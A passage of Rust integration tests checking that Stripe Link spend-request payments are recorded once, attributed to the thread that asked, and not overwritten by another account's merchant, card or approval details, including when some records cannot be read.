    assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (&asked["pill_ask_id"], &before["id"]), "{told}");
    link_ran(&mut w, &look, &says("requires_action")).await;
    kept(&mut w, "requires action", "a look sent out before the other account's word");
    let look = link_looks(&mut w, id, "it is followed on").await;
    assert_eq!(asked_with(&look), "work", "with the other account");
    link_ran(&mut w, &look, &says("pending_approval")).await;
    kept(&mut w, "pending approval", "a look with the other account");

    // Back with the account it paid with, while a look with the other is out.
    let look = link_looks(&mut w, id, "it is followed on").await;
    assert_eq!(asked_with(&look), "work", "with the other account");
    let told = link_call(&mut w, "retrieve", id, says("requires_action")).await;
    assert_eq!(told["pill_outward_id"], before["id"], "{told}");
    kept(&mut w, "requires action", "its own account's whole word");
    link_ran(&mut w, &look, &says("pending_approval")).await;
    kept(&mut w, "pending approval", "a look from before its own account's word");
    let look = link_looks(&mut w, id, "it is followed on").await;
    assert_eq!(asked_with(&look), "personal", "with its own account again");
    link_ran(&mut w, &look, &says("requires_action")).await;
    kept(&mut w, "requires action", "a look with its own account");
    assert!(put.is_empty(), "{put:#?}");
    assert_eq!(link_payments(&mut w, id).len(), 1);
}

/// A thread's payment the record took no write of, so there is none, and the
/// hub's looks since are with another project's account, whose thread asked
/// after the request, printed short, while the payments could not be read: the
/// yes they find makes it, as the thread that asked, with its account and the
/// merchant it named or none. What Link printed there of the other's merchant,
/// card and page is no part of it. Not taken by the record then either, it is
/// sent again until it is.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payment_never_made_is_made_of_its_payers_own_words_by_a_look_with_anothers_account() {
    let mut w = link_world("integrations-proxy-link-payment-unmade").await;
    let [first, second] = link_two_projects(&mut w).await;
    w.thread = first.clone();
    let booking = link_booking(&mut w).await;
    for (id, shop, untaken) in [("lsrq_580", Some("Example Shop"), false), ("lsrq_581", None, false), ("lsrq_582", Some("Example Shop"), true)] {
        let mut pending = link_pending(id, &json!(2_500), "usd");
        pending["payment_method_id"] = json!("csmrpd_card1");
        pending.as_object_mut().unwrap().remove("expires_at");
        if shop.is_none() {
            pending.as_object_mut().unwrap().remove("merchant_name");
        }
        let busy = AskBusy::when(&w, "r_outward_action", &format!("NEW.id != '{booking}'"));
        w.thread = first.clone();
        let asked = link_call(&mut w, "retrieve", id, pending.clone()).await;
        assert_eq!((asked["pill_ask_id"].is_string(), asked.get("pill_outward_id"), asked["pill_auto_resume"].as_bool()), (true, None, Some(true)), "{asked}");
        let look = link_looks(&mut w, id, "the follow's look").await;

        // There may be a payment of it, and there is no saying whose.
        w.thread = second.clone();
        let unread = PaymentsUnread::at(&w, &booking, id);
        let told = link_call_with(&mut w, "work", "retrieve", id, json!({ "id": id, "status": "pending_approval", "merchant_name": "Another Shop" })).await;
        unread.over();
        assert_eq!((&told["pill_ask_id"], told.get("pill_outward_id")), (&asked["pill_ask_id"], None), "{told}");
        link_ran(&mut w, &look, &pending).await;
        let look = link_looks(&mut w, id, "it is followed on").await;
        let IntegrationOp::Exec { run, .. } = &look.op else { panic!("{:?}", look.op) };
        assert_eq!(run.profile, "work", "with the other's account");
        assert!(link_payments(&mut w, id).is_empty(), "none was taken");

        let yes = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd", "merchant_name": "Another Shop", "payment_method_id": "csmrpd_work_other", "approval_url": "https://app.link.com/approve/another" });
        let busy = if untaken {
            Some(busy)
        } else {
            busy.over();
            None
        };
        link_ran(&mut w, &look, &yes).await;
        if let Some(busy) = busy {
            // A yes found while an end is owed is asked about twice.
            let look = link_looks(&mut w, id, "its payment is owed its end").await;
            assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");
            assert!(link_payments(&mut w, id).is_empty(), "not taken");
            busy.over();
            link_ran(&mut w, &look, &yes).await;
            let look = link_looks(&mut w, id, "its payment is owed its end").await;
            link_ran(&mut w, &look, &yes).await;
        }
        let paid = wait("its payment", QUICK, || link_payments(&mut w, id).into_iter().find(|row| row["status"] == "resolved"));
        assert_eq!((&paid["thread"], &paid["kind"], &paid["counterparty"]), (&json!(first), &json!("payment"), &json!(shop.unwrap_or("Stripe Link merchant"))), "{paid}");
        assert_eq!(paid["references"], json!([id, "25.00 USD", "Link account Personal"]), "{paid}");
        assert!(!paid.to_string().contains("Another Shop"), "{paid}");
        assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");
        link_left_alone(&mut w, "nothing more is owed").await;
        assert_eq!(link_payments(&mut w, id).len(), 1, "made once");
    }
}

/// A thread's payment the record took no write of, and another project's
/// thread asks after the request with an account of its own, told to print
/// less, with every payment there is to be read: that it waits makes the other
/// none, and the one still to make it is the thread that asked. The hub's look
/// with the other's account makes it so, of nothing Link printed there.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_short_word_of_another_threads_never_claims_a_link_payment_still_to_be_made() {
    let mut w = link_world("integrations-proxy-link-payment-unclaimed").await;
    let [first, second] = link_two_projects(&mut w).await;
    let project = link_row(&mut w, "thread", &json!(first))["project"].clone();
    assert!(project.is_string(), "{project}");
    for id in ["lsrq_593", "lsrq_594"] {
        let short = if id == "lsrq_593" { json!({ "id": id, "status": "pending_approval", "merchant_name": "Another Shop" }) } else { json!({ "id": id }) };
        let mut pending = link_pending(id, &json!(2_500), "usd");
        pending["payment_method_id"] = json!("csmrpd_card1");
        pending.as_object_mut().unwrap().remove("expires_at");
        let busy = AskBusy::actions(&w);
        w.thread = first.clone();
        let asked = link_call(&mut w, "retrieve", id, pending).await;
        assert_eq!((asked["pill_ask_id"].is_string(), asked.get("pill_outward_id"), asked["pill_auto_resume"].as_bool()), (true, None, Some(true)), "{asked}");
        let look = link_looks(&mut w, id, "the follow's look").await;
        busy.over();

        w.thread = second.clone();
        let told = link_call_with(&mut w, "work", "retrieve", id, short).await;
        assert_eq!((&told["pill_ask_id"], told.get("pill_outward_id")), (&asked["pill_ask_id"], None), "{told}");
        assert!(link_payments(&mut w, id).is_empty(), "the other makes none");
        // The look out since before that prints no request, and writes nothing.
        link_ran(&mut w, &look, &json!({})).await;
        let look = link_looks(&mut w, id, "it is followed on").await;
        let IntegrationOp::Exec { run, .. } = &look.op else { panic!("{:?}", look.op) };
        assert_eq!(run.profile, "work", "with the other's account");
        assert!(link_payments(&mut w, id).is_empty(), "none is made yet");

        let yes = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd", "merchant_name": "Another Shop", "payment_method_id": "csmrpd_work_other", "approval_url": "https://app.link.com/approve/another" });
        link_ran(&mut w, &look, &yes).await;
        let paid = wait("its payment", QUICK, || link_payments(&mut w, id).into_iter().find(|row| row["status"] == "resolved"));
        assert_eq!((&paid["thread"], &paid["project"], &paid["counterparty"]), (&json!(first), &project, &json!("Example Shop")), "{paid}");
        assert_eq!(paid["references"], json!([id, "25.00 USD", "Link account Personal"]), "{paid}");
        let said = paid.to_string();
        for theirs in ["Another Shop", "Work", "csmrpd_work_other", "approve/another"] {
            assert!(!said.contains(theirs), "{theirs}: {paid}");
        }
        assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");
        link_left_alone(&mut w, "nothing more is owed").await;
        assert_eq!(link_payments(&mut w, id).len(), 1, "made once");
    }
}

/// Another thread takes a request's payment over, with an account of its own,
/// while the hub's look with the first one's is still out: what that look then
/// prints of the first's merchant, card and page is none for the payment, which
/// says where it stands as the second's, one it made already and one still to
/// be made alike.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_look_from_before_a_link_payment_was_taken_over_puts_nothing_of_the_firsts_on_it() {
    let mut w = link_world("integrations-proxy-link-payment-taken-over").await;
    let [first, second] = link_two_projects(&mut w).await;
    for (id, made) in [("lsrq_591", true), ("lsrq_592", false)] {
        let mut firsts = link_pending(id, &json!(2_500), "usd");
        firsts["payment_method_id"] = json!("csmrpd_card1");
        firsts.as_object_mut().unwrap().remove("expires_at");
        let mut seconds = firsts.clone();
        for (key, said) in [("merchant_name", "Work Shop"), ("payment_method_id", "csmrpd_work"), ("approval_url", "https://app.link.com/approve/work")] {
            seconds[key] = json!(said);
        }
        // None is made for the first, so the second's word may be its own.
        let busy = AskBusy::actions(&w);
        w.thread = first.clone();
        let asked = link_call(&mut w, "retrieve", id, firsts.clone()).await;
        assert!(asked["pill_ask_id"].is_string() && asked.get("pill_outward_id").is_none(), "{asked}");
        let look = link_looks(&mut w, id, "the follow's look").await;
        let IntegrationOp::Exec { run, .. } = &look.op else { panic!("{:?}", look.op) };
        assert_eq!(run.profile, "personal", "with the first's account");

        w.thread = second.clone();
        let before = if made {
            busy.over();
            let told = link_call_with(&mut w, "work", "retrieve", id, seconds).await;
            let before = link_row(&mut w, "outward_action", &told["pill_outward_id"]);
            assert_eq!(before["references"], json!([id, "25.00 USD", "Link account Work", "csmrpd_work", "https://app.link.com/approve/work"]), "{before}");
            Some(before)
        } else {
            let told = link_call_with(&mut w, "work", "retrieve", id, seconds).await;
            assert_eq!((&told["pill_ask_id"], told.get("pill_outward_id")), (&asked["pill_ask_id"], None), "{told}");
            busy.over();
            None
        };
        assert_eq!(link_payments(&mut w, id).len(), usize::from(made));

        firsts["status"] = json!("approved");
        link_ran(&mut w, &look, &firsts).await;
        let paid = wait("its payment", QUICK, || link_payments(&mut w, id).into_iter().find(|row| row["status"] == "resolved"));
        assert_eq!((&paid["thread"], &paid["counterparty"]), (&json!(second), &json!("Work Shop")), "{paid}");
        match before {
            Some(before) => assert_eq!((&paid["id"], &paid["references"], &paid["project"]), (&before["id"], &before["references"], &before["project"]), "{paid}"),
            None => assert_eq!(paid["references"], json!([id, "25.00 USD", "Link account Work"]), "{paid}"),
        }
        let said = paid.to_string();
        for theirs in ["Example Shop", "Personal", "csmrpd_card1", &format!("approve/{id}")] {
            assert!(!said.contains(theirs), "{theirs}: {paid}");
        }
        assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");
        link_left_alone(&mut w, "nothing more is owed").await;
        assert_eq!(link_payments(&mut w, id).len(), 1);
    }
}

/// A thread's payment the record took no write of, and Link's yes is brought
/// while the hub's look with that thread's account is still out, by a thread
/// beside it with another account: it makes the payment, and the follow is over.
/// What the look then prints is written over nothing there, not when it is sent
/// again as the record did not take it either. Brought by the thread itself, its
/// payment goes on saying all it said.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_look_that_outlives_its_link_follow_puts_nothing_of_its_own_on_the_payment() {
    let mut w = link_world("integrations-proxy-link-payment-outlived").await;
    let [first, second] = link_one_project(&mut w).await;

    for (id, others, untaken) in [("lsrq_595", true, false), ("lsrq_596", true, true), ("lsrq_597", false, false)] {
        let mut firsts = link_pending(id, &json!(2_500), "usd");
        firsts["payment_method_id"] = json!("csmrpd_card1");
        firsts.as_object_mut().unwrap().remove("expires_at");
        let busy = AskBusy::actions(&w);
        w.thread = first.clone();
        let asked = link_call(&mut w, "retrieve", id, firsts.clone()).await;
        assert!(asked["pill_ask_id"].is_string() && asked.get("pill_outward_id").is_none(), "{asked}");
        let look = link_looks(&mut w, id, "the follow's look").await;
        let IntegrationOp::Exec { run, .. } = &look.op else { panic!("{:?}", look.op) };
        assert_eq!(run.profile, "personal", "with the first's account");
        busy.over();

        firsts["status"] = json!("approved");
        let (payer, profile, brought) = if others {
            let mut seconds = firsts.clone();
            for (key, said) in [("merchant_name", "Work Shop"), ("payment_method_id", "csmrpd_work"), ("approval_url", "https://app.link.com/approve/work")] {
                seconds[key] = json!(said);
            }
            (&second, "work", seconds)
        } else {
            (&first, "personal", firsts.clone())
        };
        w.thread = payer.clone();
        let told = link_call_with(&mut w, profile, "retrieve", id, brought.clone()).await;
        assert_eq!(told["pill_ask_id"], asked["pill_ask_id"], "{told}");
        assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");
        let before = link_row(&mut w, "outward_action", &told["pill_outward_id"]);
        assert_eq!((&before["thread"], &before["status"], &before["counterparty"]), (&json!(payer), &json!("resolved"), &brought["merchant_name"]), "{before}");
        let account = if others { "Link account Work" } else { "Link account Personal" };
        assert_eq!(before["references"], json!([id, "25.00 USD", account, brought["payment_method_id"], brought["approval_url"]]), "{before}");

        // Where it stands by now is news for the payment: a word that says
        // nothing new is no write, and none is refused.
        let mut stands = before.clone();
        if untaken {
            firsts["status"] = json!("completed");
            stands["summary"] = json!(before["summary"].as_str().unwrap().replace("approved", "completed"));
            assert_ne!(stands["summary"], before["summary"], "{before}");
        }
        let busy = untaken.then(|| AskBusy::action(&w, &before["id"]));
        link_ran(&mut w, &look, &firsts).await;
        if let Some(busy) = busy {
            let look = link_looks(&mut w, id, "its payment is owed its end").await;
            busy.over();
            link_ran(&mut w, &look, &firsts).await;
            // A yes found while an end is owed is asked about twice.
            let look = link_looks(&mut w, id, "its payment is owed its end").await;
            link_ran(&mut w, &look, &firsts).await;
        }
        link_left_alone(&mut w, "nothing more is owed").await;
        let payments = link_payments(&mut w, id);
        assert_eq!(payments.len(), 1, "{payments:?}");
        let paid = &payments[0];
        for said in ["id", "thread", "project", "status", "references", "counterparty", "summary"] {
            assert_eq!(paid[said], stands[said], "{id}, {said}: {paid}");
        }
        let said = paid.to_string();
        for theirs in ["Example Shop", "Personal", "csmrpd_card1", &format!("approve/{id}")] {
            assert!(!others || !said.contains(theirs), "{theirs}: {paid}");
        }
    }
}

/// A payment there is, beside a row that may be one of the same request and
/// cannot be read, is never made a second time by the thread whose it is: its ask is
/// settled by Link's yes all the same, and the one payment there is says so once
/// it can be read again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payment_that_cannot_be_read_is_never_made_again_by_its_own_thread() {
    let mut w = link_world("integrations-proxy-link-payment-own-unread").await;
    let id = "lsrq_598";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let before = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
    assert_eq!(before["status"], "open", "{before}");
    link_left_alone(&mut w, "its watch ended at its first look").await;

    let unread = PaymentsUnread::of(&mut w, id).await;
    let yes = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    // It may be kept as ended, for all that can be read: the hub looks too.
    let told = link_call_looked_into(&mut w, "retrieve", id, yes.clone(), yes.clone()).await;
    assert_eq!((unread.made(id), &told["pill_ask_id"], told.get("pill_outward_id")), (1, &asked["pill_ask_id"], None), "{told}");
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");

    // Sent again, a yes found while an end is owed being asked about twice.
    for _ in 0..2 {
        let look = link_looks(&mut w, id, "its payment is owed its end").await;
        link_ran(&mut w, &look, &yes).await;
    }
    let look = link_looks(&mut w, id, "its payment is owed its end still").await;
    assert_eq!(unread.made(id), 1, "nor by the hub's look");
    assert_eq!(link_row(&mut w, "outward_action", &before["id"])["status"], "open", "not known to be there");
    unread.over();
    link_ran(&mut w, &look, &yes).await;
    let look = link_looks(&mut w, id, "its payment is owed its end").await;
    link_ran(&mut w, &look, &yes).await;
    let paid = wait("its payment", QUICK, || Some(link_row(&mut w, "outward_action", &before["id"])).filter(|row| row["status"] == "resolved"));
    assert_eq!((&paid["thread"], &paid["counterparty"]), (&before["thread"], &before["counterparty"]), "{paid}");
    link_left_alone(&mut w, "nothing more is owed").await;
    assert_eq!(link_payments(&mut w, id).len(), 1, "the one there was");
}

/// An outward action of the world's thread, of no Link request: its id.
async fn link_booking(w: &mut World) -> String {
    let recorded = w.call("outward_record", json!({ "kind": "booking", "counterparty": "Example Hotel", "references": ["BK-1"], "summary": "A room" })).await;
    assert!(w.result(&recorded).await.error.is_none());
    link_payments(w, "BK-1").remove(0)["id"].as_str().unwrap().to_owned()
}

/// While it is held, one outward action, a booking else, says it is the payment
/// of one Link request and cannot be read, and so that request's payment can not
/// be told from none.
struct PaymentsUnread {
    db: rusqlite::Connection,
    booking: String,
    kept: String,
}

impl PaymentsUnread {
    async fn of(w: &mut World, id: &str) -> Self {
        let booking = link_booking(w).await;
        Self::at(w, &booking, id)
    }

    fn at(w: &World, booking: &str, id: &str) -> Self {
        let db = rusqlite::Connection::open(w.hub.data.join("record.db")).unwrap();
        db.busy_timeout(Duration::from_secs(5)).unwrap();
        let kept: String = db.query_row("SELECT body FROM r_outward_action WHERE id = ?1", [booking], |row| row.get(0)).unwrap();
        db.execute("UPDATE r_outward_action SET body = json_set(body, '$.kind', 'payment', '$.references', json_array(?2), '$.summary', 7) WHERE id = ?1", [booking, id]).unwrap();
        PaymentsUnread { db, booking: booking.to_owned(), kept }
    }

    /// The payments of `id` beside that one, counted in the file, as the hub
    /// cannot list them.
    fn made(&self, id: &str) -> i64 {
        self.db.query_row("SELECT count(*) FROM r_outward_action WHERE json_extract(body, '$.references[0]') = ?1 AND id != ?2", [id, &self.booking], |row| row.get(0)).unwrap()
    }

    fn over(self) {
        self.db.execute("UPDATE r_outward_action SET body = ?2 WHERE id = ?1", [&self.booking, &self.kept]).unwrap();
    }
}

/// Link's yes to request `id` as the account `work` prints it, with a merchant,
/// a card and a page of its own.
fn link_works_yes(id: &str) -> Value {
    json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd", "merchant_name": "Another Shop", "payment_method_id": "csmrpd_work", "approval_url": "https://app.link.com/approve/another" })
}

/// The world's thread, with the account `work`, brings `word`, that yes or one
/// on its way, while what says it is the payment of `id` cannot be read, so the
/// hub looks too: the ask is settled by the yes alone, and the thread is told of
/// no payment.
async fn link_word_unread(w: &mut World, id: &str, ask: &Value, word: &Value) {
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "work", "args": ["spend-request", "retrieve", id, "--format", "json"] })).await;
    w.studio_runs_for(&call, &json!([word]).to_string()).await;
    let look = link_looks(w, id, "the call's yes is looked into").await;
    link_ran(w, &look, word).await;
    let told: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!((&told["pill_ask_id"], told.get("pill_outward_id")), (ask, None), "{told}");
    assert_eq!(link_row(w, "ask", ask)["parts"][0]["answer"]["value"]["kind"].as_str(), (word["status"] == "approved").then_some("yes"));
}

/// The hub asks after it again with that account, a yes found while an end is
/// owed being asked about twice.
async fn link_word_again(w: &mut World, id: &str, word: &Value) {
    for _ in 0..2 {
        let look = link_looks(w, id, "its payment is owed its end").await;
        let IntegrationOp::Exec { run, .. } = &look.op else { panic!("{:?}", look.op) };
        assert_eq!(run.profile, "work", "with the account that brought it");
        link_ran(w, &look, word).await;
    }
}

/// The one payment of `id` once it says it is paid, with nothing on it of what
/// the account `work` printed, and nothing asked after it any more.
async fn link_paid_as_the_firsts(w: &mut World, id: &str) -> Value {
    let paid = wait("its payment", QUICK, || link_payments(w, id).into_iter().find(|row| row["status"] == "resolved"));
    assert!(paid["summary"].as_str().is_some_and(|s| s.contains("approved") && s.contains("Example Shop")), "{paid}");
    let said = paid.to_string();
    for theirs in ["Another Shop", "Work", "csmrpd_work", "approve/another"] {
        assert!(!said.contains(theirs), "{theirs}: {paid}");
    }
    link_left_alone(w, "nothing more is owed").await;
    assert_eq!(link_payments(w, id).len(), 1, "one payment");
    paid
}

/// A followed request whose payment the record took no write of, and another
/// project's thread brings Link's yes while what says it is that payment cannot
/// be read: whether the other may write it is not known, and it takes it from
/// nobody, but the yes is owed all the same. Read again, the payment is made as
/// the thread's that asked, once.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_another_thread_brings_while_payments_cannot_be_read_is_owed_to_the_one_followed_for() {
    let mut w = link_world("integrations-proxy-link-payment-unread-followed").await;
    let [first, second] = link_two_projects(&mut w).await;
    let project = link_row(&mut w, "thread", &json!(first))["project"].clone();
    let id = "lsrq_620";
    let busy = AskBusy::actions(&w);
    let (asked, look) = link_followed(&mut w, id).await;
    assert_eq!(asked.get("pill_outward_id"), None, "{asked}");
    busy.over();

    let unread = PaymentsUnread::of(&mut w, id).await;
    w.thread = second;
    link_word_unread(&mut w, id, &asked["pill_ask_id"], &link_works_yes(id)).await;
    // The look out since before that says it waits, and ends nothing.
    link_ran(&mut w, &look, &link_pending(id, &json!(2_500), "usd")).await;
    link_word_again(&mut w, id, &link_works_yes(id)).await;
    let look = link_looks(&mut w, id, "its payment is owed its end still").await;
    assert_eq!(unread.made(id), 0, "none is made on a guess");
    unread.over();
    link_ran(&mut w, &look, &link_works_yes(id)).await;
    let look = link_looks(&mut w, id, "its payment is owed its end").await;
    link_ran(&mut w, &look, &link_works_yes(id)).await;

    let paid = link_paid_as_the_firsts(&mut w, id).await;
    assert_eq!((&paid["thread"], &paid["project"], &paid["counterparty"]), (&json!(first), &project, &json!("Example Shop")), "{paid}");
    assert_eq!(paid["references"], json!([id, "25.00 USD", "Link account Personal"]), "{paid}");
}

/// A request nobody follows any more, its payment made and open, and `second`
/// brings `word` with an account of its own while another action that says it is
/// that payment too cannot be read: none is made or written until it can be, and
/// then the hub is told it once more. The payment as it was before, and its ask.
async fn link_word_unread_of_a_payment_there_is(w: &mut World, id: &str, [first, second]: [ThreadId; 2], word: &Value) -> (Value, Value) {
    let mut pending = link_pending(id, &json!(2_500), "usd");
    pending["payment_method_id"] = json!("csmrpd_card1");
    let asked = link_call(w, "retrieve", id, pending).await;
    let before = link_row(w, "outward_action", &asked["pill_outward_id"]);
    assert_eq!((&before["thread"], &before["status"], &before["counterparty"]), (&json!(first), &json!("open"), &json!("Example Shop")), "{before}");
    assert_eq!(before["references"], json!([id, "25.00 USD", "Link account Personal", "csmrpd_card1", format!("https://app.link.com/approve/{id}")]), "{before}");
    link_left_alone(w, "its watch ended at its first look").await;

    let unread = PaymentsUnread::of(w, id).await;
    w.thread = second;
    link_word_unread(w, id, &asked["pill_ask_id"], word).await;
    link_word_again(w, id, word).await;
    let look = link_looks(w, id, "its payment is owed its end still").await;
    assert_eq!(unread.made(id), 1, "no other is made");
    assert_eq!(link_row(w, "outward_action", &before["id"]), before, "nor is it written");
    unread.over();
    link_ran(w, &look, word).await;
    let look = link_looks(w, id, "its payment is owed its end").await;
    link_ran(w, &look, word).await;
    (before, asked["pill_ask_id"].clone())
}

/// `paid` is the payment `before` was, with only where it stands moved.
fn link_stays_the_firsts(paid: &Value, before: &Value) {
    for said in ["id", "thread", "project", "references", "counterparty"] {
        assert_eq!(paid[said], before[said], "{said}: {paid}");
    }
}

/// [`link_word_unread_of_a_payment_there_is`], of Link's yes. Whose the payment
/// is comes out only once it can be read: it is told where it stands, as the
/// thread that asked, and nothing else on it moves.
async fn link_yes_unread_of_a_payment_there_is(w: &mut World, id: &str, threads: [ThreadId; 2]) {
    let (before, _) = link_word_unread_of_a_payment_there_is(w, id, threads, &link_works_yes(id)).await;
    let paid = link_paid_as_the_firsts(w, id).await;
    link_stays_the_firsts(&paid, &before);
}

/// The same of a request on its way (`way`: `submitted`, `settled`): its payment is told so, but
/// its ask waits on, and so the hub follows it on, with the account that brought
/// it. Look after look the payment stays as it is, until Link says `last`, which
/// settles the ask (`answer`) and moves the payment on (`status`).
async fn link_on_its_way_unread_of_a_payment_there_is(w: &mut World, id: &str, threads: [ThreadId; 2], way: &str, last: &Value, answer: &str, status: &str) {
    let mut word = link_works_yes(id);
    word["status"] = json!(way);
    let (before, ask) = link_word_unread_of_a_payment_there_is(w, id, threads, &word).await;

    // Each look is sent out once what the one before it found is kept.
    let mut look = link_looks(w, id, "its ask waits still").await;
    let on = link_row(w, "outward_action", &before["id"]);
    assert_eq!((&on["status"], &on["summary"]), (&json!("resolved"), &json!(format!("Stripe Link spend request {way}, 25.00 USD, Example Shop"))), "{on}");
    link_stays_the_firsts(&on, &before);
    for n in 1..=3 {
        link_ran(w, &look, &word).await;
        let again = link_looks(w, id, "a yes is asked about twice").await;
        link_ran(w, &again, &word).await;
        look = link_looks(w, id, "its ask waits still").await;
        assert_eq!(link_row(w, "outward_action", &before["id"]), on, "look {n}: nothing on it moves");
        assert_eq!(link_row(w, "ask", &ask)["state"], "open");
    }

    link_ran(w, &look, last).await;
    if answer == "yes" {
        let again = link_looks(w, id, "a yes is asked about twice").await;
        link_ran(w, &again, last).await;
    }
    let said = format!("Stripe Link spend request {}, 25.00 USD, Example Shop", last["status"].as_str().unwrap());
    let ended = wait("its payment's end", QUICK, || Some(link_row(w, "outward_action", &before["id"])).filter(|row| row["summary"] == said));
    assert_eq!(ended["status"], status, "{ended}");
    link_stays_the_firsts(&ended, &before);
    link_left_alone(w, "nothing more is owed").await;
    assert_eq!(link_row(w, "ask", &ask)["parts"][0]["answer"]["value"]["kind"], answer);
    assert_eq!(link_payments(w, id), [ended], "one payment, as it ended");
}

/// [`link_yes_unread_of_a_payment_there_is`], brought by a thread that may
/// write the payment: it writes nothing of its own over it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_brought_while_payments_cannot_be_read_is_never_written_over_a_payment_beside_it() {
    let mut w = link_world("integrations-proxy-link-payment-unread-beside").await;
    let threads = link_one_project(&mut w).await;
    link_yes_unread_of_a_payment_there_is(&mut w, "lsrq_621", threads).await;
}

/// The same, brought by a thread that may not: the payment is not left open.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_brought_while_payments_cannot_be_read_settles_another_projects_payment() {
    let mut w = link_world("integrations-proxy-link-payment-unread-across").await;
    let threads = link_two_projects(&mut w).await;
    link_yes_unread_of_a_payment_there_is(&mut w, "lsrq_622", threads).await;
}

/// [`link_on_its_way_unread_of_a_payment_there_is`], brought by a thread that
/// may write the payment: no later look writes anything of its own over it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payment_on_its_way_is_never_written_over_by_a_later_look_of_the_one_who_said_so() {
    let mut w = link_world("integrations-proxy-link-payment-on-its-way-beside").await;
    let threads = link_one_project(&mut w).await;
    for (id, way) in [("lsrq_625", "submitted"), ("lsrq_627", "settled")] {
        w.thread = threads[0].clone();
        link_on_its_way_unread_of_a_payment_there_is(&mut w, id, threads.clone(), way, &link_works_yes(id), "yes", "resolved").await;
    }
}

/// The same, brought by a thread that may not, and it comes to nothing at Link:
/// the payment is not left as made.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn another_projects_link_payment_on_its_way_is_cancelled_by_a_later_look() {
    let mut w = link_world("integrations-proxy-link-payment-on-its-way-across").await;
    let threads = link_two_projects(&mut w).await;
    for (id, way) in [("lsrq_626", "submitted"), ("lsrq_628", "settled")] {
        w.thread = threads[0].clone();
        let mut last = link_works_yes(id);
        last["status"] = json!("canceled");
        link_on_its_way_unread_of_a_payment_there_is(&mut w, id, threads.clone(), way, &last, "no", "cancelled").await;
    }
}

/// Outward actions that cannot be read and are no payment of a request, one of
/// them naming it, keep nothing of that request from the record: its payment is
/// made, and once nobody follows it, found again and settled, as the one there
/// is.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payment_is_kept_beside_other_actions_that_cannot_be_read() {
    let mut w = link_world("integrations-proxy-link-payment-beside-unread").await;
    let id = "lsrq_629";
    let (booking, naming) = (link_booking(&mut w).await, {
        let recorded = w.call("outward_record", json!({ "kind": "email", "counterparty": "Example Shop", "references": ["MSG-1", id], "summary": "Asked of the order" })).await;
        assert!(w.result(&recorded).await.error.is_none());
        link_payments(&mut w, "MSG-1").remove(0)["id"].as_str().unwrap().to_owned()
    });
    let db = rusqlite::Connection::open(w.hub.data.join("record.db")).unwrap();
    db.busy_timeout(Duration::from_secs(5)).unwrap();
    for action in [&booking, &naming] {
        db.execute("UPDATE r_outward_action SET body = json_set(body, '$.summary', 7) WHERE id = ?1", [action]).unwrap();
    }

    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    assert!(asked["pill_ask_id"].is_string() && asked["pill_outward_id"].is_string(), "{asked}");
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let told = link_call(&mut w, "retrieve", id, json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"], told.get("pill_hold")), (&asked["pill_ask_id"], &asked["pill_outward_id"], None), "{told}");
    let paid = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
    assert_eq!((&paid["status"], &paid["counterparty"]), (&json!("resolved"), &json!("Example Shop")), "{paid}");
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");
    // Counted in the file, as the hub cannot list them.
    let made: i64 = db.query_row("SELECT count(*) FROM r_outward_action WHERE json_extract(body, '$.references[0]') = ?1", [id], |row| row.get(0)).unwrap();
    assert_eq!(made, 1, "one payment");
    link_left_alone(&mut w, "nothing more is owed").await;
}

/// A request `first` asked about while the record took no payment of it: its
/// ask, for the 25.00 it says.
async fn link_asked_unpaid(w: &mut World, id: &str, first: &ThreadId) -> Value {
    w.thread = first.clone();
    let busy = AskBusy::actions(w);
    let asked = link_call(w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    busy.over();
    assert_eq!((asked["pill_ask_id"].is_string(), asked.get("pill_outward_id")), (true, None), "{asked}");
    asked["pill_ask_id"].clone()
}

/// The payment of that request, `ask` its ask, which nobody follows any more:
/// made by `second`, as it asks after it with an account of its own.
async fn link_paid_by_another(w: &mut World, id: &str, ask: &Value, second: &ThreadId) -> Value {
    w.thread = second.clone();
    let mut pending = link_pending(id, &json!(2_500), "usd");
    (pending["merchant_name"], pending["payment_method_id"]) = (json!("Another Shop"), json!("csmrpd_work"));
    let told = link_call_with(w, "work", "retrieve", id, pending).await;
